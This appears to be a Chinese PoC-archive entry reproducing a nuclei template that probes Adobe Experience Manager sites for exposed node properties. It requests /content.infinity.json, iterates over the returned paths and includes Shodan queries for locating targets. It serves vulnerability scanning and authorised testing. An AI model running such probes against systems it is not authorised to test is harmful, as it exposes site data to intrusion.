---
title: 'aem-dump-contentnode: AEM Dump Content Node Properties'
cve: ''
severity: 中危
type: ''
vendor: adobe
product: AEM Dump Content Node
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-dump-contentnode.yaml
biupoc_url: https://poc.biu.life/ti/vuzrXM_-JqiXdhlxWwxpOtsjU-52CTD9_fSJfVnAQga0t7y2CTFCR5f2r8Gjuro3GrQkyQCpOH7ABNupr7KxqO_kXKtG7n8
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfigurations/aem/aem-dump-contentnode.yaml
- https://mygit.osfipin.com/release/78768129
- https://www.scribd.com/document/750003702/nykaa
---

# aem-dump-contentnode: AEM Dump Content Node Properties

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vuzrXM_-JqiXdhlxWwxpOtsjU-52CTD9_fSJfVnAQga0t7y2CTFCR5f2r8Gjuro3GrQkyQCpOH7ABNupr7KxqO_kXKtG7n8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：AEM Dump Content Node
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Node Properties are exposed in AEM Dump.

## PoC

```yaml
id: aem-dump-contentnode

info:
  name: AEM Dump Content Node Properties
  author: DhiyaneshDK
  severity: medium
  description: Node Properties are exposed in AEM Dump.
  reference:
    - https://www.slideshare.net/0ang3el/hacking-aem-sites
  classification:
    cpe: cpe:2.3:a:adobe:experience_manager_cloud_service:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    vendor: adobe
    product: experience_manager_cloud_service
    shodan-query:
      - http.title:"AEM Sign In"
      - http.component:"Adobe Experience Manager"
  tags: misconfig,aem,adobe,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/content.infinity.json"
      - "{{BaseURL}}/{{path}}"

    iterate-all: true

    extractors:
      - type: json
        part: body
        name: path
        json:
          - '.[]'
        internal: true
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"rep:privileges":['

      - type: word
        part: header
        words:
          - application/json

      - type: status
        status:
          - 200
# digest: 4a0a0047304502206448b9ded26c146c52debfac8b0f34858fb81132bc09156e84684fd6f2b6ea3e022100ff01fae576774c34fdd93b619b7cbafa4b5f7b92028409c517b24dd45fdb9af6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aem-dump-contentnode-aem-dump-content-node-properties.yaml`](../../pocs/2025/2025_aem-dump-contentnode-aem-dump-content-node-properties.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-dump-contentnode.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfigurations/aem/aem-dump-contentnode.yaml
- https://mygit.osfipin.com/release/78768129
- https://www.scribd.com/document/750003702/nykaa
